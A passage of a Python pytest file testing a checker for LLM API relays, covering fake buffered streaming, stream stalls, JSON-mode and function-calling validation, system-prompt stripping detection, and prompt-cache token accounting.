    assert any(f.title == "疑似假流式 / 整包缓冲输出" and f.severity == Severity.MEDIUM for f in fs)
    assert any(f.title == "流式传输指标" and f.severity == Severity.INFO for f in fs)
    assert r.verdict.value == "fail"


def test_analyze_chat_fake_buffered_stream_by_ratio() -> None:
    """多块但 TTFT 占 >=92% 且 decode<=50ms（Nginx 整包冲刷）→ MEDIUM 假流式。"""
    r = _r(
        name="流式响应",
        streaming=True,
        latency_ms=1000,
        ttft_ms=960,
        content="a" * 100,
        stream_metrics={
            "chunk_count": 15,
            "ttft_ms": 960,
            "decode_ms": 30,
            "tpot_ms": 2.1,
            "decode_tps": 466.7,
            "itl_samples": 14,
            "itl_p50_ms": 2.0,
            "itl_p95_ms": 3.0,
            "itl_p99_ms": 3.0,
            "itl_max_ms": 3.0,
            "buffered_ratio": 0.96,
        },
    )
    fs = analyze_chat(r)
    assert any(f.title == "疑似假流式 / 整包缓冲输出" and f.severity == Severity.MEDIUM for f in fs)
    assert r.verdict.value == "fail"


def test_analyze_chat_stream_mid_stall_is_low_not_fail() -> None:
    """中途卡顿（ITL p99 飙升）→ LOW 告警 + INFO 遥测，保持 PASS。"""
    r = _r(
        name="流式响应",
        streaming=True,
        latency_ms=2600,
        ttft_ms=150,
        content="a" * 100,
        stream_metrics={
            "chunk_count": 12,
            "ttft_ms": 150,
            "decode_ms": 2400,
            "tpot_ms": 218.2,
            "decode_tps": 4.6,
            "itl_samples": 11,
            "itl_p50_ms": 30.0,
            "itl_p95_ms": 1200.0,
            "itl_p99_ms": 1850.0,
            "itl_max_ms": 2000.0,
            "buffered_ratio": 0.058,
        },
    )
    fs = analyze_chat(r)
    assert any(
        f.title == "流式传输中途卡顿 / ITL 抖动大" and f.severity == Severity.LOW for f in fs
    )
    assert not any("假流式" in f.title for f in fs)
    assert r.verdict.value == "pass"


def test_analyze_chat_smooth_stream_and_poisoned_metrics() -> None:
    """平滑真流仅出 INFO 遥测；畸形/bool stream_metrics 不崩溃。"""
    smooth = _r(
        name="流式响应",
        streaming=True,
        latency_ms=700,
        ttft_ms=100,
        content="a" * 120,
        stream_metrics={
            "chunk_count": 20,
            "ttft_ms": 100,
            "decode_ms": 600,
            "tpot_ms": 31.6,
            "decode_tps": 31.7,
            "itl_samples": 19,
            "itl_p50_ms": 30.0,
            "itl_p95_ms": 36.0,
            "itl_p99_ms": 38.0,
            "itl_max_ms": 40.0,
            "buffered_ratio": 0.143,
        },
    )
    fs = analyze_chat(smooth)
    assert len(fs) == 1
    assert fs[0].title == "流式传输指标" and fs[0].severity == Severity.INFO
    assert smooth.verdict.value == "pass"

    poison = _r(
        name="流式响应",
        streaming=True,
        content="short",
        stream_metrics={"chunk_count": True, "ttft_ms": "bad", "itl_p99_ms": None},
    )
    assert analyze_chat(poison) == []


# ── RA-2：JSON Schema / Function Calling / System指令生效 / Prompt Cache ──


def test_analyze_chat_json_mode_validation_paths() -> None:
    """JSON 模式：严格通过、代码围栏告警、多余字段告警、非 JSON 与 schema 缺失失败。"""
    good = _r(name="JSON 模式", content='{"name":"张三","age":28,"city":"北京"}')
    assert analyze_chat(good) == []
    assert good.verdict.value == "pass"

    fenced = _r(name="JSON 模式", content='```json\n{"name":"张三","age":28,"city":"北京"}\n```')
    fs_f = analyze_chat(fenced)
    assert any("代码围栏" in f.title and f.severity == Severity.LOW for f in fs_f)
    assert fenced.verdict.value == "pass"

    extra_strict = _r(
        name="JSON 模式", content='{"name":"张三","age":28,"city":"北京","extra":"x"}'
    )
    fs_e = analyze_chat(extra_strict)
    assert any("多余字段" in f.title and f.severity == Severity.LOW for f in fs_e)

    # json_object 降级模式允许额外字段，不报 strict 多余字段
    extra_fallback = _r(
        name="JSON 模式(json_object降级)",
        content='{"name":"张三","age":28,"city":"北京","extra":"x"}',
    )
    assert analyze_chat(extra_fallback) == []

    plain = _r(name="JSON 模式", content="姓名张三，年龄28，城市北京。")
    fs_p = analyze_chat(plain)
    assert any("未返回合法 JSON 对象" in f.title and f.severity == Severity.MEDIUM for f in fs_p)
    assert plain.verdict.value == "fail"

    bad_fence = _r(name="JSON 模式", content="```json\n{not json}\n```")
    assert any("未返回合法 JSON 对象" in f.title for f in analyze_chat(bad_fence))
    assert bad_fence.verdict.value == "fail"

    arr = _r(name="JSON 模式", content='["张三", 28, "北京"]')
    assert any("未返回合法 JSON 对象" in f.title for f in analyze_chat(arr))

    bad_schema = _r(name="JSON 模式", content='{"name":"","age":true,"city":123}')
    fs_s = analyze_chat(bad_schema)
    assert any("Schema 校验失败" in f.title and f.severity == Severity.MEDIUM for f in fs_s)
    assert bad_schema.verdict.value == "fail"


def test_analyze_chat_function_calling_validation_paths() -> None:
    """Function Calling：tool_calls/content 共存、JSON 回退、静默剥离、错误函数名与畸形参数。"""
    good_tc = _r(
        name="Function Calling",
        content="让我来帮你查北京天气",
        tool_calls=[
            {
                "id": "c1",
                "type": "function",
                "function": {"name": "get_weather", "arguments": '{"location":"北京"}'},
            }
        ],
    )
    assert analyze_chat(good_tc) == []
    assert good_tc.verdict.value == "pass"

    # 兼容直接把 tool_calls 序列化在 content 中 + arguments 为 dict 的形态
    good_fallback = _r(
        name="Function Calling",
        content='[{"type":"function","function":{"name":"get_weather","arguments":{"location":"上海"}}}]',
    )
    assert analyze_chat(good_fallback) == []

    stripped = _r(name="Function Calling", content="北京今天晴，25度。")
    fs_st = analyze_chat(stripped)
    assert any("未触发工具调用" in f.title and f.severity == Severity.MEDIUM for f in fs_st)
    assert stripped.verdict.value == "fail"

    bad_bracket = _r(name="Function Calling", content="[not valid json")
    assert any("未触发工具调用" in f.title for f in analyze_chat(bad_bracket))

    wrong_fn = _r(
        name="Function Calling",
        tool_calls=[{"function": {"name": "search_web", "arguments": '{"q":"weather"}'}}],
    )
    fs_wf = analyze_chat(wrong_fn)
    assert any("未定义函数" in f.title and f.severity == Severity.MEDIUM for f in fs_wf)
    assert wrong_fn.verdict.value == "fail"

    bad_args = _r(
        name="Function Calling",
        tool_calls=[{"function": {"name": "get_weather", "arguments": "{broken"}}],
    )
    fs_ba = analyze_chat(bad_args)
    assert any("参数 Schema 无效" in f.title and f.severity == Severity.MEDIUM for f in fs_ba)
    assert bad_args.verdict.value == "fail"

    empty_loc = _r(
        name="Function Calling",
        tool_calls=[{"function": {"name": "get_weather", "arguments": '{"location":"  "}'}}],
    )
    assert any("参数 Schema 无效" in f.title for f in analyze_chat(empty_loc))
    assert empty_loc.verdict.value == "fail"


def test_analyze_chat_system_ack_compliance() -> None:
    """正向 System Prompt 生效探针：带 [SYS-ACK-91] 通过，缺失 → HIGH + security + FAIL。"""
    ok_res = _r(name="System指令生效", content="[SYS-ACK-91] 你好！")
    assert analyze_chat(ok_res) == []
    assert ok_res.verdict.value == "pass"

    stripped = _r(name="System指令生效", content="你好！有什么我可以帮你的？")
    fs = analyze_chat(stripped)
    assert any(
        f.title == "System Prompt 被静默剥离或篡改"
        and f.severity == Severity.HIGH
        and f.category == "security"
        for f in fs
    )
    assert stripped.verdict.value == "fail"


def test_analyze_usage_prompt_cache_details() -> None:
    """prompt_tokens_details.cached_tokens：合法放行、超 prompt 报 LOW、畸形/负数/非对象报 LOW。"""
    ok_usage = {
        "prompt_tokens": 100,
        "completion_tokens": 20,
        "total_tokens": 120,
        "prompt_tokens_details": {"cached_tokens": 80},
    }
    assert analyze_usage(ok_usage, _r(content="hello world")) == []

    over = {
        "prompt_tokens": 50,
        "completion_tokens": 20,
        "total_tokens": 70,
        "prompt_tokens_details": {"cached_tokens": 80},
    }
    fs_over = analyze_usage(over, _r(content="hello"))
    assert any(
        f.title == "cached_tokens 超过 prompt_tokens" and f.severity == Severity.LOW
        for f in fs_over
    )

    bad_val = {
        "prompt_tokens": 50,
        "completion_tokens": 20,
        "total_tokens": 70,
        "prompt_tokens_details": {"cached_tokens": True},
    }
    assert any(f.title == "Token 缓存统计字段异常" for f in analyze_usage(bad_val))

    neg_val = {
        "prompt_tokens": 50,
        "completion_tokens": 20,
        "total_tokens": 70,
        "prompt_tokens_details": {"cached_tokens": -5},
    }
    assert any(f.title == "Token 缓存统计字段异常" for f in analyze_usage(neg_val))

    bad_details = {
        "prompt_tokens": 50,
        "completion_tokens": 20,
        "total_tokens": 70,
        "prompt_tokens_details": "not-a-dict",
    }
    assert any(f.title == "Token 缓存统计字段异常" for f in analyze_usage(bad_details))
